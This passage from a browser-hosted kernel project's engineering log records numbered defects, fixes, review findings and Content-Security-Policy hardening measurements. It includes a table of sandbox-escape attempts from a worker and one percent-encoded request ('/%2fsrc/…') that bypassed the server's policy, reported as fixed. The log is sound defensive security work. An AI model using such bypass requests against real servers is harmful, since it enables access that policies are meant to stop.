145. **A throw out of the redirection path left a stage parked in `write` forever.** An ambiguous
    redirect, an unknown job spec or a bad substitution threw past BOTH the pipe-close loop and the
    wait: `cat big | cat > '*'` left the shell holding the pipe's read end, so the first stage
    filled 64 KiB, parked, and never got EPIPE — with no job row, so nothing could reap it. Every
    opened fd leaked with it, 1,021 occurrences exhausting `OPEN_MAX`. The cleanup is now a function
    that runs in a `finally`, the spawn loop is its own function so no `break` can step past it,
    and expansion failures are error RETURNS.
146. **A 4,096-byte line was split in half and both halves ran.** The read loop split one read on
    newlines, justified by the terminal's canonical mode — but the same loop reads a SCRIPT, where
    fd 0 is a pipe and there is no line discipline. Measured: a 4,090-byte first line made
    `echo hello` into `echo h` plus `sh: ello: command not found`, and with a multi-byte character
    at the seam the word `echo` itself was torn and both halves ran. The loop now carries the
    partial tail between reads with a streaming decoder.
147. **`%1` had no unambiguous spelling until it expanded to TWO words.** A job spec expanding to
    the positive leader pid signalled one stage, so `sleep 60 | sleep 60 &` then `kill %1` left the
    second stage running for its full minute. Expanding to `-pgid` made `kill %1` into `kill -3`,
    and `kill` reads a leading `-<digits>` as a signal — POSIX's obsolescent form — so the call
    answered `usage:` with signal 3 consumed and no target. **Pids here start at 1, so a job's
    group is routinely a number that is also a signal.** A job spec now expands to `--` and the
    negative group. A spec is also a whole word or it is literal, so `cat /tmp/a%20b` is a path.
148. **`/dev/zero` is 256 bytes, so a `-c` shell with no stdin fed 256 NULs to every reader.**
    `ensureStdin` opened it to hold fd 0, but `sh -c "wc -c"` then printed 256 where it must print
    0. `/dev/null` is in the same directory and is 0 bytes.
149. **The kernel advertised nine signals it could not honour.** `signalOf` accepts STOP, TSTP,
    TTIN, TTOU, CONT, QUIT, ILL, ABRT and SEGV; `FATAL_DEFAULT` held four rows. So `kill -ABRT
    <pid>` returned 0, the target's blocked `read` answered -EINTR, `drainSignals` discarded the
    bit and the process kept running, where POSIX's default for each is to terminate. QUIT, ABRT,
    ILL and SEGV are now fatal by default. **STOP, TSTP, TTIN, TTOU and CONT remain accepted and
    inert**, because there is no stopped state in this kernel to put a process into.
150. **Smaller, each with its own fix:** `wantX` + `create` created a file and skipped the execute
    check (now ENOENT); `chdir` answered EACCES for a non-executable file and ENOTDIR for the same
    mistake on a generated mount, because the permission check ran before the type check (now type
    first, so the `-ENOTDIR` line is reachable); a failed `dup` in a redirected builtin CLOSED the
    shell's stdout, after which `pipe2` handed out fd 1 as a pipe end (now the save is checked and
    the redirection refused); `wait $!` was a silent no-op for a multi-stage job because it matched
    only pgids (now pid or pgid); a backgrounded builtin answered `command not found`, exit 127
    (now refused with a reason, exit 2); a `UsageError` from EXPANSION was reported as a defect in
    the shell with a stack trace and exit 70 (now a usage error, exit 2); `ls` stripped trailing
    whitespace off the last column, so a file named `"  "` printed as a blank line; `ps` discarded
    its operands and exited 0 for `ps 123`; `head -n` with no argument said "use -n n"; and
    `sleep 0.0000000001` rounded to a zero-nanosecond sleep.
151. **`head -1` had to be supported, not refused.** It was refused as an obsolescent form, and
    MILESTONES.md M5's own headline proof is written `yes | head -1`. A program may not refuse the
    spelling its own acceptance criterion uses.
152. **The property four programs were written around had no spelling in this system.** `cat`,
    `head`, `grep` and `std.eachLine` all stream rather than slurp, and every one cites
    `yes | head -1` as the reason — a case no check could reach, because there was no endless
    source: `/dev/zero` is an honest finite 256-byte file. `yes` is the eleventh program where the
    milestone asked for ten.
153. **M5 shows constraint 121's flake too, and it fails closed.** `--negative spawn-self` reported
    "39 expectation(s) about the control itself unmet" ONCE in the eight runs taken while M5 was
    being closed: the page comes out BROKEN with zero labels recorded, so every declared label
    reads as "recorded no expectation by that name". The cause is now identified — constraint 155,
    a per-kernel-boot stall, 0 in 360 boots idle against 3 in 540 under contention. **A run that
    could not be measured is reported as BROKEN, never as a pass.** Treat a single red here as
    unmeasured and re-run it alone, with Chrome given time to exit — `pkill` returns before it is
    gone.
154. **Findings the review returned that were ANSWERED rather than fixed**, each with the reason.
    - **`exec` requires READ permission as well as execute**, so a `--x` program is refused where
      Linux would run it. KEPT: this kernel has to read the program text to run it. For uid 0,
      `#may` ignores the read bit anyway.
    - **`chdir` puts no ceiling on the stored cwd**, so `mkdir a; cd a` in a loop grows `p.cwd`
      without bound and every later path call of that process pays `joinPath` + `normalize` over it
      On the kernel thread (constraint 56's 200 ms). KEPT: Linux is equally unbounded here, the
      growth is linear in syscalls the process made, and a ceiling would be a number with no source.
    - **The exec gate has no timeout**, so a `store` operation that never settles wedges every
      FUTURE exec rather than only its own. KEPT: nothing in `store` can fail to settle —
      `iocore.request` wraps everything and returns an errno — and a timeout would answer it by
      running two program reads into one shared buffer, which is what the gate prevents.
    - **`SynthFS` checks ANY execute bit** where the VFS checks the triad for the caller's
      credential. KEPT and recorded at the line (constraint 129): every generated node is served
      0o555 or 0o444, so the two models agree on every file that exists. The divergence is latent
      and it over-grants.
    - **`env.write` can return a SHORT count and every program tests only `< 0`.** KEPT as a
      recorded shape: a full pipe parks rather than short-counting, and `src/libos/syscall.mjs`'s
      `write` already loops, so there is no caller to fix and no check that could fail. The address
      is `src/libos/std.mjs`'s `out`.
    - **`ps` joins argv with spaces**, so `sh -c "echo a b"` renders as `sh -c echo a b`. KEPT:
      `/proc/<pid>/cmdline` is NUL-separated and carries the information.

## What root-causing m4b's intermittent BROKEN found

155. **A program fetch MUST be bounded, because `spawn` cannot answer until it resolves.** The
    kernel loads a program over HTTP (constraint 41: a process never fetches its own), so an
    unbounded `fetch` makes process creation HANG rather than fail: the caller waits on a reply that
    never comes, with no errno, nothing in the trace, and no way to tell a slow origin from a dead
    one. `programImage` now fetches under a 5 s deadline through `AbortController` — not a racing
    timer, which would leave the original request outstanding — and retries once.
    `programFetchTimeouts` and `programFetchRetries` are published so the bound cannot quietly
    become the normal path.
    MEASURED: `bench/kernel-churn/probe.py` boots kernels and does nothing else — **0 stalls in 360
    boots idle; 3 in 540 under threefold contention, 0.56% per boot**, two of them on exactly this
    await. At that rate a page booting thirteen kernels fails about 1 run in 14, which is what
    `www/m4b.html` was doing at 1 in 12. M5 narrowed the scope: `SYS_spawn` no longer fetches at
    all (constraint 123), so what `programImage` still serves is the page's own `t: "spawn"`, and
    that is where the measured stall was.
156. **`www/m4b.html`'s intermittent BROKEN is exposure, not a defect in what it tests.** It is
    the only check that boots one kernel per proof — thirteen per run — so it meets constraint 155's
    per-boot risk thirteen times, and it fails CLOSED. Ruled out by measurement before this was
    found, each recorded so nobody re-runs them: the proof count (11 vs 13, unchanged), orphaned
    process workers (a `shutdown` sweep, unchanged), the spin stage's CPU burn (1.5 s vs 10 s,
    unchanged), the server's threading (already threaded), the listen backlog (1 vs 5 vs 128
    unchanged, zero listen-queue overflows in `netstat -s -p tcp`), and truncated modules from the
    byte-range server (`bench/kernel-churn/rangetest.py`: eight range forms byte-exact, four
    malformed forms refused).
    The listen backlog is ruled out for this path and not in general: 16 processes importing one
    URL at the same instant lost 6 of 480 connections to `socketserver`'s backlog of 5. Both
    measurements stand; concurrency profile is the variable.
    And "load" means memory. The contention figure was taken with `sysctl vm.swapusage` reading
    10.6 GB of 11.3 GB used and 64 MB of free RAM. Under that pressure `--only m1` was killed
    mid-run. No jetsam record named the process, so the kill mechanism is not established and must
    not be asserted. The 0.56%-per-boot rate is an upper bound taken under that pressure.
    And a slow check is not a dead one: m2 was reported here as "never finishes" on the strength
    of an empty unbuffered log and a `pgrep` reading zero, and it then completed in 105.55 s with
    all 92 expectations passing.

## M4a — the terminal gets a real window

Measured 2026-11-16 on Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro / 120 Hz / dpr 2, by
`scripts/check.py --only m4a` (26 expectations, 6.38 s), `scripts/check.py --negative pty-detach`
(6 red, 20 intact) and `node bench/m3-synth/probe.mjs` (98 host checks).

157. **A window is a file description, and `poll` is how a process waits on it.** M4a's
    `/dev/console` is an `F_WIN` description with a row in `src/kernel/files.mjs`'s ops table and a
    row in `pollOne`, so a terminal process waits on its window and its pty master in ONE call.
    What it costs to get wrong: parked in `read(master)` at idle with nothing flowing, the
    keystrokes queue unread and the keys are dead indefinitely. MEASURED as the state the kernel
    reports: with the shell at a prompt and no output moving, park state reads `inflight: "poll"`
    for the relay, holding fd 3 kind 5 (`F_WIN`) and fd 4 kind 8 (`F_PTY_M`). M7 replaces the one
    producer of that description — `open("/dev/console")` — with `win_create`, and the ops row and
    the poll row survive unchanged.
158. **A character device is not a generated file, and `/dev`'s read-only mount is about its
    TREE.** `/dev` is `MNT_RO` because no file can be created, renamed or unlinked there; writing to
    `/dev/console` changes no tree. So `open` carves one exception out of the mount's write refusal,
    asked of `SynthFS.chardevAt` — a lookup over names DECLARED in `src/kernel/devfs.mjs`'s
    CHARDEVS table, never a generator call, because `/dev/trace`'s generator renders the whole
    trace and `open` asks this on every open of every generated mount. `O_CREAT` is still refused.
    The order of the two tests is load-bearing and was wrong first. Taking the node before the
    refusal changed what a write to a path that does not exist answers — `open("/proc/nope",
    O_WRONLY)` went from EROFS to ENOENT — and `bench/m3-synth/probe.mjs`'s `/proc refuses open
    with O_CREAT with EROFS` is the check that caught it.
159. **A device file with no device is ENXIO; a window that existed and was destroyed is
    EHOSTGONE.** The mount table is static at boot (constraint 78) and a window is not. A relay
    must be able to tell "there is no terminal here" from "the terminal closed" — the first is a
    configuration, the second is a hangup that must raise SIGHUP on the foreground group.
    `docs/ABI.md` reserved EHOSTGONE for the second (errno 100) and M4a is its first caller.
160. **A keystroke is the one readiness in this system that arrives with no syscall reply behind
    it, so the console wakes `poll` itself.** `pollWake` is hooked on `reply` (constraint 109) and a
    keystroke passes through no funnel: it is a `postMessage` from the page. Without the explicit
    wake a relay parked in `poll` sleeps until its timeout. The `pollWakeEnabled` flag governs this
    wake too, through one `pollWakeAll` spelling.
161. **A terminal widget MUST NOT echo.** The character a user sees is the pty's echo, which
    travelled widget → `/dev/console` → `term` → `write(master)` → the line discipline → back.
    A widget that echoed locally would look identical and would satisfy M4a's proof with no pty
    Behind it. It is also wrong in substance: `ECHO` is a termios flag the program owns, and a
    password prompt clears it.
    The control cuts at `Pty.writeInput`, which accepts its bytes and discards them, so every
    other link keeps working. Measured: exactly `echo ok`, the echo clause, the shell-ran-it
    clause, the Ctrl-C clause, the Ctrl-D clause and the verdict go red; the other twenty hold,
    INCLUDING `the window delivered the keystroke to the kernel` at 11 of 11 bytes.
162. **Enter is line feed, not carriage return.** `src/kernel/pty.mjs` commits a canonical line on
    byte 10 and implements no `ICRNL`, so a terminal sending 13 types a line the shell never
    receives: the discipline echoes the bare CR, the cursor returns to column 0, and `read(slave)`
    stays parked for ever. MEASURED — the first defect in `src/wm/terminal.mjs`, and the symptom
    was a prompt that accepted typing and never answered. `bench/m5-sh/program.mjs` writes `"\n"`.
163. **"Not responding" is the age of the oldest uncollected keystroke, not the absence of a
    syscall.** A process in `sleep 60` makes no syscall and is perfectly well; a window with input
    waiting that nobody is taking is the condition a user means. The kernel's existing heartbeat
    samples it — O(1), edge-triggered. Thresholds are `docs/designs/fidelity-first.md`'s: caption at
    1,000 ms, End Process affordance at 5,000 ms. MEASURED: 1,020 ms and 4,006 ms after the first
    transition, from a kernel reporting `staleMs: 5026` at level 2.
    Hysteresis is the drain, NOT A second time. Entering needs a stale queue; Leaving needs an
    Empty one, so a process that reads one byte of a thousand has not recovered. Both edges are
    checked on the DOM caption rather than on a class or a flag. Measured clearing: 26 ms after a
    relay opened the device. The proof attaches a window with NO relay, which keeps test-only
    behaviour out of a shipped program.
164. **`bench/m3-provider/probe.mjs`'s `implied directories exist` had been red since M5.** It
    compared the mount's top level against the literal `["include","lib"]`, and M5 added eleven
    `bin/*` rows to `USR_ENTRIES`. Nobody saw it go red because the host probes are not in
    `scripts/check.py`'s registry and are run by hand. Now derived from the manifest.
165. **Two M4a defects were found by reading the code and both became checks.** Both paths HAD a
    caller and were wrong anyway. `Console.detach` cleared the keystroke queue and left
    `unreadSince` set, so `staleMs` kept growing against a window that no longer existed and the
    detector reported a DESTROYED window as not responding. Shown capable of failing by removing
    the single line that fixes it: exactly `after detach nothing is stale` and `and the level drops
    rather than latching at 2` move, and the other 63 hold (`bench/m7-win/probe.mjs` now carries
    the section). And `term` called `waitpid` after its loop unconditionally, so every exit that
    left a live child parked it for ever — including the CEILING, the path that exists to report a
    session that stopped. It now hangs up on its shell with SIGHUP first.

## M4a's adversarial review — nine findings, eight fixed and one answered

One critic, given the diff and the acceptance criteria and not the author's conclusion. All nine
were real. Five are the same KIND of mistake — a guard present in the code being ported or in a
sibling path, dropped by the new one.

166. **A shipped program must not discard a return the shell already checks.** `term` discarded
    `setpgid` and `tcsetpgrp`: with `setpgid` refused the shell stays in the relay's group,
    `tcsetpgrp` then finds no such group, and `fgPgid` points at the RELAY — so Ctrl-C raises
    SIGINT on the terminal emulator instead of the shell. Teardown then sends SIGHUP to `-pid`, a
    group that does not exist, gets -ESRCH, and parks in `waitpid` on a shell nothing has hung up,
    with no `why` set because `why` is assigned after the wait. **A path with a live caller is not
    thereby verified.**
167. **A count raised before `fds.add` must be undone when `fds.add` fails.** `openChardev` raised
    the device's open count and `fds.add` answers -EMFILE at `OPEN_MAX`, so the count never came
    back down. `pipe2` and `pty_open` both undo their end counts; the chardev arm did not.
168. **Two guards the window port dropped, both about a surface smaller than the window.** webxp's
    `clampBox` floors the size at `MIN_W`×`MIN_H` and takes `Math.max(surface.w - MIN_VISIBLE, 0)`
    as the upper bound. Without them a `Win` built before its desktop is laid out — measuring
    `{w: 0, h: 0}` — came out 0×0 at x = -72: off the left edge with NONE of the title bar on
    screen, and it stayed there until some gesture re-ran `apply()`.
    `bench/m4a-window/probe.mjs` is the check, and both mutations fire on named subsets: dropping
    the floor moves 10 labels, dropping the `Math.max` moves 2.
169. **A pointer gesture needs a re-entrancy guard, and the port dropped webxp's.** A second
    pointer re-entered `#startDrag` while a gesture was live: `drag` was overwritten and a second
    listener set added, then the first gesture's `up` saw a different pointer id and returned
    WITHOUT removing its own three listeners, and once the second gesture cleared `drag` it
    short-circuited for ever. Three leaked listeners per re-entry. The gesture now carries its own
    `end`.
170. **An unread receipt is not an account.** `console-fed` carries how many bytes the device TOOK
    of the bytes it was OFFERED, and it exists because a terminal that loses input silently is the
    one failure a user cannot diagnose — which it was, because the page dispatched the message and
    nothing consumed it. `the window delivered the keystroke to the kernel` now asserts three
    facts: the device counted the bytes, it took every byte offered, and it dropped none.
171. **An edge-triggered state must be published where the state is REPLACED.** `console-attach`
    installs a new device at level 0, and `sample()` reports only transitions — so a re-attach
    after a wedged window produced no transition and the page's caption stayed "(Not Responding)"
    over a brand-new device with an empty queue. The level is now posted unconditionally at attach.
172. **A check must not re-read the state its readiness gate resolved on.** `check_m4a` re-read
    `phase` after `ready_expr` had already settled on it, and the page's self-typing fallback could
    fire in between — the check would type nothing and the run would end UNMEASURABLE with nothing
    to say why. The fallback budget is now 60 s, which cannot elapse between two adjacent evaluates.
173. **An argument accepted and ignored is worse than one refused.** `--ceiling` used
    `Number(x) || default`, which swallows `0` and every non-numeric value, so `term --ceiling 0`
    ran a thirty-second session and said nothing.
174. **ANSWERED, not fixed: teardown's `pollWake` is ungated and `--negative no-poll-wake`
    under-proves because of it.** The control's claim — "a parked `poll` then only ever answers
    from its own timeout" — holds for the reply path and not for teardown's fd sweep, which calls
    `pollWake` without testing `pollWakeEnabled`. Left alone deliberately: gating it would change
    the label set that control declares (3 labels in m4b today). The comment on `pollWakeAll`
    records it where a reader meets it.

## What two real-browser runs found that nine green checks did not

Every one of these is a HARNESS defect or a browser assumption, and none was reachable from
`scripts/check.py` as written.

175. **`setPointerCapture` throws on an untrusted pointerId in Firefox, and it was load-bearing.**
    `DOMException: Element.setPointerCapture: Invalid pointer id`, thrown at `src/wm/window.mjs`'s
    own line. It ran BEFORE the gesture's listeners were attached, so the throw aborted
    `#startDrag` and the title bar went dead to the mouse while the keyboard move kept working.
    **Chrome 157 does not throw for a synthetic pointerId 1** — measured both ways — so the
    geometry proof was green on the engine it runs on and the window was undraggable on another.
    The fix is not the try/catch. The listeners go on the owner document, which is what tracking a
    pointer outside the element requires; the capture is an optimisation, attempted last, and its
    error is recorded on the gesture. A critic raised this call and the author dismissed it on the
    grounds that the label was green.
176. **A geometry assertion must not depend on the operator's window size.** The proof used the
    page's `#desktop`. Reported from a 191 px-wide desktop: a 300 px window is then wider than its
    own surface, the clamp pins x at `surface.w - MIN_VISIBLE`, and the window CANNOT move
    horizontally. The proof asserted an exact delta of 20, got 0, and was correct about a window
    behaving exactly as the clamp requires. It now builds its own fixed-size
    `box-sizing:border-box` surface and ASSERTS the fixture is the size it asked for; the narrow
    case moved to `bench/m4a-window/probe.mjs`.
177. **A fixture that can only be satisfied by one driver reports every other run as a product
    failure.** The echo section required `drivenBy === 'cdp'`, so a page that typed for itself
    failed by construction with `echoed true, ran true` in the same line; and a person who types
    their own line can never produce `echo typed`, so a hand-driven session reported FAIL on a
    working terminal — measured, 62 real keystrokes, "echoed false, ran false", verdict FAIL.
    Three drivers are now distinguished — `check`, `hand`, `page` — and `hand-driven` is its own
    VERDICT, neither ok nor FAIL. `scripts/check.py` requires `ok`, so the third value cannot
    weaken the gate.
178. **A conjunction cannot name what failed.** `ok: a && b && c` publishes one bit, so the page
    log said only `FAIL echo`. Each section now scores NAMED clauses and reports an unmeasured
    clause as `null` rather than as false. The very next run named its own failure as `the fixture
    is the size it asked for`, at 702x420 against a 700x420 request: `getBoundingClientRect`
    includes the border.
179. **A fixture must not leave a dead window on screen.** Every proof terminated its own kernel
    and left its frame on the desktop, so the page finished showing two windows that still took
    keystrokes and had nothing behind them. Reported as "I am unable to type into the terminals";
    constraint 40's rule applied to the product. Proof windows are destroyed with their kernels,
    and the page ends by opening ONE live session. Verified by driving real keys into it afterwards:
    32 trusted keystrokes, `echo hello-from-a-real-keyboard` echoed by the pty and run by the shell.
180. **One timer could not serve both a driver and a person.** The wait for real keystrokes was
    60 s so it could not elapse between the check's `settle` and its first `evaluate`; a person
    then sat in front of an apparently hung terminal for a minute, measured at 66 s for the whole
    run. It is now two waits: a short one on the driver declaring itself, then a long one on that
    driver's keys. The page completes in 8.6 s unattended.

## M4a, after the operator used it

181. **"Not responding" requires somebody who was supposed to respond.** A relay that had not
    opened `/dev/console` YET was indistinguishable from one that had died. Reported from a real
    browser: a terminal that said "(Not Responding)" while it was still coming up — the WRONG
    DIAGNOSIS, not a late one. `Console.openedEver` is the gate: until a process has opened the
    device the level stays 0 and the device reports `starting`, rendered as "(Starting…)". Once set
    it stays set, so a relay that opened the device and then died has `openedEver` true and `opens`
    back at 0 and the caption greys. Both axes are edge-reported: acquiring a first opener does not
    change the level, so a page told only about levels left "(Starting…)" on a working terminal for
    ever. The control moved exactly two labels and leaves the other 75.
182. **The detector's own proof was testing the wrong fixture, and the fix exposed it.** `pHealth`
    attached a window with NO relay at all, which constraint 181 now classifies as starting rather
    than wedged — so the proof would have passed against nothing. It is re-based on the honest
    condition: build a WORKING terminal, prove it works, kill its emulator through the kernel's own
    `end-process` path, and only then type.
183. **`until(async () => …)` passed vacuously, because a Promise is truthy.** The page's poll
    helper tested `what()` rather than `await what()`, so the first asynchronous predicate given to
    it returned true IMMEDIATELY and its clause measured nothing.
184. **`www/m4a.html?live=1` exists because "the terminal is not responding" had four possible
    causes and the page distinguished none of them.** The kernel may not have come up; `/usr` may
    have been refused; the relay may never have been spawned; or the relay may be running and not
    reading. Only the last is a defect in this milestone. Live mode boots ONE kernel, reports the
    mount state and the relay's pid, waits for a prompt, and on failure prints what the relay is
    parked in and what the device reports.

## M5, after the operator used it

Found by a parallel session working on M5 and merged in here. **These were committed as 155
and 156 and are renumbered 185 and 186**: on that branch those numbers were free, and on this
one they are the program-fetch and m4b-flake constraints above.

185. **A proof that drains a pipe must own every writer on it.** `p_exec` backgrounded `sleep 30 &`
    through a real shell, then drained the shell's output and read `/proc/<pid>/cmdline` after —
    which cannot work: the drain waits for EOF, and EOF waits for the LAST writer, which is the
    backgrounded job holding the stdout it inherited. The proof sat in `read` for the full thirty
    seconds. It PASSED throughout, so no check could see it; what showed it was timestamping the
    page's own log lines — 30.9 s of a 40.3 s page, now 1.0 s of 9.6 s. Two fixes were unavailable:
    `sleep 30 > /dev/null &` is -EROFS because `/dev` is MNT_RO, and shortening the sleep does not
    help because the drain's duration IS what the job has to outlive. The order is the fix — find
    the job in `/proc` while it lives, kill it, then drain.
186. **A progress line must name what is RUNNING, not what finished.** Every `say` in `www/m5.html`
    came after its `await runProof`, so while `p_exec` ran for 31 seconds the page read as though
    `p_builtins` had hung. The page now prints `… <mode>` before each proof.

## M6 — neuter the process realm

Measured on Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro unless a row says otherwise. The
two harnesses are `bench/m6-realm/csp-probe.py` (four policy deliveries against a stand-in module
worker, with its own second origin) and `bench/m6-realm/probe.mjs` plus
`bench/m6-realm/controls.py` (the lockdown under Node, and three mutations of it). The product
gate is `scripts/check.py --only m6`, with `--negative no-lockdown` and `--negative no-csp`.

187. **A Content-Security-Policy on the document does nothing for a dedicated module worker's
    loader.** Four deliveries measured, one page load each, `bench/m6-realm/csp-probe.py`; the
    `document` column is behaviour-identical to `none` and reports ZERO violations.

    | attempted from the worker | none | document | worker | both |
    |---|---|---|---|---|
    | `navigator.storage` → write an OPFS file | reached | reached | **reached** | **reached** |
    | `fetch`, `XMLHttpRequest` | reached | reached | refused (`connect-src`) | refused |
    | `indexedDB`, `caches` | reached | reached | **reached** | **reached** |
    | `new Worker(blob)` | reached | reached | reached † | reached † |

    † `worker-src 'none'` refused it when this was first measured, and that directive had to come
    out: constraint 206. The realm strip is what closes a nested worker, which is what constraint 53
    asked for in the first place.
    | `URL.createObjectURL` | reached | reached | **reached** | **reached** |
    | `eval`, `new Function` | reached | reached | refused (no `'unsafe-eval'`) | refused |
    | computed `import("da"+"ta:…")` | reached | reached | refused (`script-src-elem`) | refused |
    | computed `import("<other origin>/x.mjs")` | reached | reached | refused (`script-src-elem`) | refused |
    | `import("blob:…")` | reached | reached | reached | reached |
    | `import("/src/abi.mjs")` static | reached | reached | reached | reached |
    | violation events in-realm | 0 | 0 | 10 | 10 |

    So the policy is served on the response that CREATES the realm. `scripts/serve.py` sends it
    for every path under `src/libos/` — a prefix and not a filename, because that directory IS the
    process realm in file form and the worker's entry path belongs to
    `src/kernel/kernel.mjs`'s `RUNTIME_URL`. The off-origin row needs a cooperating second origin:
    a module script is fetched in CORS mode, so the probe starts a second loopback server sending
    `Access-Control-Allow-Origin: *`; without it that row would read "refused" for a reason the
    policy had nothing to do with.
188. **Constraint 139 named the wrong delivery point, and this corrects it.** The policy is the
    answer; the document is not the place. 139 is otherwise unchanged and its measurement stands.
189. **The policy and the realm strip are DISJOINT, and both are required.** The policy leaves
    ambient OPFS, `indexedDB`, `caches` and `URL.createObjectURL` untouched (187), so only the
    strip closes them; `import(expr)` is the module loader and not `fetch`, so only the policy
    closes that. The two negative controls assert the disjointness: `--negative no-lockdown` must
    break every realm clause while every loader clause HOLDS, and `--negative no-csp` the reverse.
    Measured: 14 red / 17 intact and 8 red / 23 intact.
190. **`blob:` MUST stay in `script-src`, so `URL.createObjectURL` MUST leave the realm.** A
    program image IS a blob URL (`src/kernel/exec.mjs`), so a policy that refused the scheme would
    refuse every program. With the scheme allowed, a process that can mint a blob URL can evaluate
    text no linker ever saw — measured, `import blob` reached under every delivery.
    `revokeObjectURL` goes with it so nobody puts half the pair back.
191. **`script-src` without `'unsafe-eval'` refuses `eval` and `new Function`, inside the program
    as well as in the worker.** Measured both ways — `EvalError: … because 'unsafe-eval' is not an
    allowed source of script` from the worker's own code AND from inside a blob module. No program
    in `src/bin/` evaluates text; a program that needed `eval` would make the policy unshippable.
192. **A policy delivered on the worker script DOES reach a module imported from `blob:`.** The
    load-bearing case, because a program is never the worker's own script. Measured from inside
    the blob: the computed `data:` import, the off-origin import and `eval` were all refused there
    under the `worker` delivery and all three reached under `none`.
193. **`SharedWorker` and `importScripts` are not in a Chrome 157 dedicated module worker at
    all**, so the lockdown reports them ABSENT rather than stripped. They stay on the target list
    anyway: "the platform happens not to expose it here" is not a boundary. The `credit-absent`
    mutation in `bench/m6-realm/controls.py` keeps the distinction honest.
194. **The `WebSocket` constructor does NOT throw under `connect-src 'none'`.** It returns, the
    violation fires, and the connection is refused asynchronously — measured as
    `webSocket REACHED constructed` with a `connect-src ws://…` violation beside it. A check
    asserting "the constructor failed" would pass only because of the realm strip. The strip makes
    the binding absent; the policy makes the connection impossible.
195. **A faulted process is a ZOMBIE in `/proc`, not an absence**, so MILESTONES.md M6's "`/proc`
    shows it faulted" is asserted as `state: zombie`, `exitkind: 1` (STAT_KILLED),
    `exitvalue: 6` (SIGABRT). The first version asserted the directory was GONE and failed: a
    reaped process keeps its pid for the ~2 s terminate quarantine (constraint 14).
196. **The lockdown MUST fail closed, and nothing in a browser can reach that path.** Every target
    on Chrome 157 is configurable, so `lockdown()` never has to refuse there — and a mechanism
    with no live caller is unverified. It is reached with a double under Node
    (`bench/m6-realm/probe.mjs`, 25 checks) and its coupling is proved by three mutations
    (`bench/m6-realm/controls.py`): a SHALLOW delete, which is the realistic mistake because
    nothing in a worker realm is an own property and `delete obj[name]` therefore returns true and
    removes nothing; Removing the verification; and crediting an absent binding as stripped. The
    mutation harness caught a clause in the probe that passed over a report that was never produced
    (`remaining.length === 0` is true of the caught default when `lockdown` throws).
197. **A program's `run` may be async, and `{ ...promise }` spreads to `{}`.** Every capability
    constraint 41 removes is promise-shaped, so the program that demonstrates the hole cannot
    finish in one synchronous turn — and the libos used to post `data: { ...program.run(env, m) }`
    unawaited, which would have sent an EMPTY result with nothing saying why. The libos awaits it,
    a rejected promise faults the process exactly as a throw does, and every program in `src/bin/`
    stays synchronous because a syscall blocks in `Atomics.wait`.
198. **A dynamic root-relative specifier does not resolve inside a program.** `import("/x.mjs")`
    from a blob module answers `Failed to resolve module specifier` before any policy is
    consulted, because a blob URL has an opaque path (constraint 125). M6's positive control
    therefore imports `self.location.origin + "/src/abi.mjs"`, which is also the honest statement
    of what the policy still permits (199).
199. **What M6 does not close, recorded rather than implied.** `script-src 'self'` means a program
    can still dynamically import ANY same-origin module, so the loader is bounded by what the
    server serves rather than by what the kernel allows. CSP source expressions cannot name a
    path without an origin, and the origin is a runtime port, so narrowing this further is not
    expressible in the header. It is also why M6 is **hardening and not a security boundary** —
    say so wherever M6 is described; `MILESTONES.md`, `src/libos/lockdown.mjs` and the check's own
    note all do.
200. **M6 ships no document policy, deliberately.** It would buy nothing for the subject (187) and
    the document is the supervisor every bench boots through: `www/m4a.html` holds the kernel's own
    `MessagePort`, every page carries inline script, and `scripts/check.py` byte-compares served
    bytes against disk — so a nonce cannot be injected and a document policy would have to carry
    `'unsafe-inline'`.

## M6's adversarial review — six findings, all six fixed

The critic was given the artifact and the acceptance criteria and not the author's conclusion. It
ran the host probe, the mutation harness, `--list`, `--controls` and `check_links`, scored both new
controls' failed/held partitions clause by clause, and grepped the tree for any in-tree use of the
eleven stripped bindings.

201. **A percent-encoded leading slash served the process realm with no policy.** `GET
    /%2fsrc/libos/process.mjs` returned `process.mjs` byte-for-byte — 13,675 bytes, status 200 —
    and NO `Content-Security-Policy`, because `unquote` runs after `urlparse`, `posixpath.normpath`
    preserves the two leading slashes `%2f` produces, and `translate_path` collapses them and
    serves the file anyway. A process worker created from that URL had an unbounded module loader.
    The commit before it had claimed "seven spellings checked, including percent-encoded", which
    was true of an encoded slash in the MIDDLE of the path and not of a leading one.
    **Fixed by asking the resolved FILE, never the spelling**: `_in_process_realm` defers to
    `translate_path`, the same resolution that decides which bytes are sent. Verified over thirteen
    spellings either side of the boundary, and `_assert_policy` in `scripts/check.py` asserts the
    `%2f` form on the wire before Chrome starts — with the bug restored, that gate refuses at exit
    3 and names the two spellings.
202. **The `/proc` read raced the terminate quarantine.** The clause proving the bypass program
    faulted reads `/proc/<pid>/status`, and a reaped pid leaves the table when
    `TERM_QUARANTINE_MS = 2,200` expires (constraint 14). The read was being done by a FRESHLY
    SPAWNED process — a worker start, the libos module graph re-fetched because every response is
    `no-store`, and `measureClock(200000)` — with nothing bounding that below 2.2 s on a loaded
    machine. Fixed twice over: the read now runs on an ALREADY-LIVE process through a second `go`
    with new argv, and an ENOENT answer is reported as `expired` and raised as UNMEASURABLE.
203. **An abandoned waiter's timer deleted a later waiter for the same message.** `www/m6.html`'s
    `expect` keys waiters by message type, so a second `expect('results')` replaces the first —
    and the first's timer still fired and deleted the SECOND one, after which the message landed
    in a pending queue `expect` only reads on entry. Reachable only here, because the fault race
    abandons a `results` waiter by design. The timer now retires only its own entry.
204. **Making a program's `run` awaitable removed a serialization the synchronous version held by
    construction.** A second `go` arriving while an async `run` is suspended would start a
    concurrent run in the same realm and post a second result — and the kernel satisfies
    `results.length >= goCount` at the first, so the extra is orphaned. The fix is a GUARD and not
    a queue: a caller that breaks the invariant now faults naming it.
205. **Two documentation defects of the kind this repo treats as defects.** A comment in
    `src/libos/lockdown.mjs` said a failed removal was "recorded by its absence from `where`"
    directly above the line that pushes it INTO `where`. And `p_verify` still computed and returned
    a `procGone` field that nothing read and that was always false. Both removed.

## What a second engine found, in an hour, with M6 already green

206. **`worker-src 'none'` on a worker's own script stops Firefox starting that worker.** Firefox
    applies a worker script's own `worker-src` to that worker's creation, so the policy M6 shipped
    told Firefox to refuse the very worker it describes and no process ever ran. Chrome applies the
    directive to workers created BY the realm. Bisected on Firefox 156.0.1 against Chrome
    157.0.8103.52, one headless run per variant:

    | policy on `src/libos/process.mjs` | Firefox |
    |---|---|
    | `…; worker-src 'none'` (as shipped) | the worker never starts |
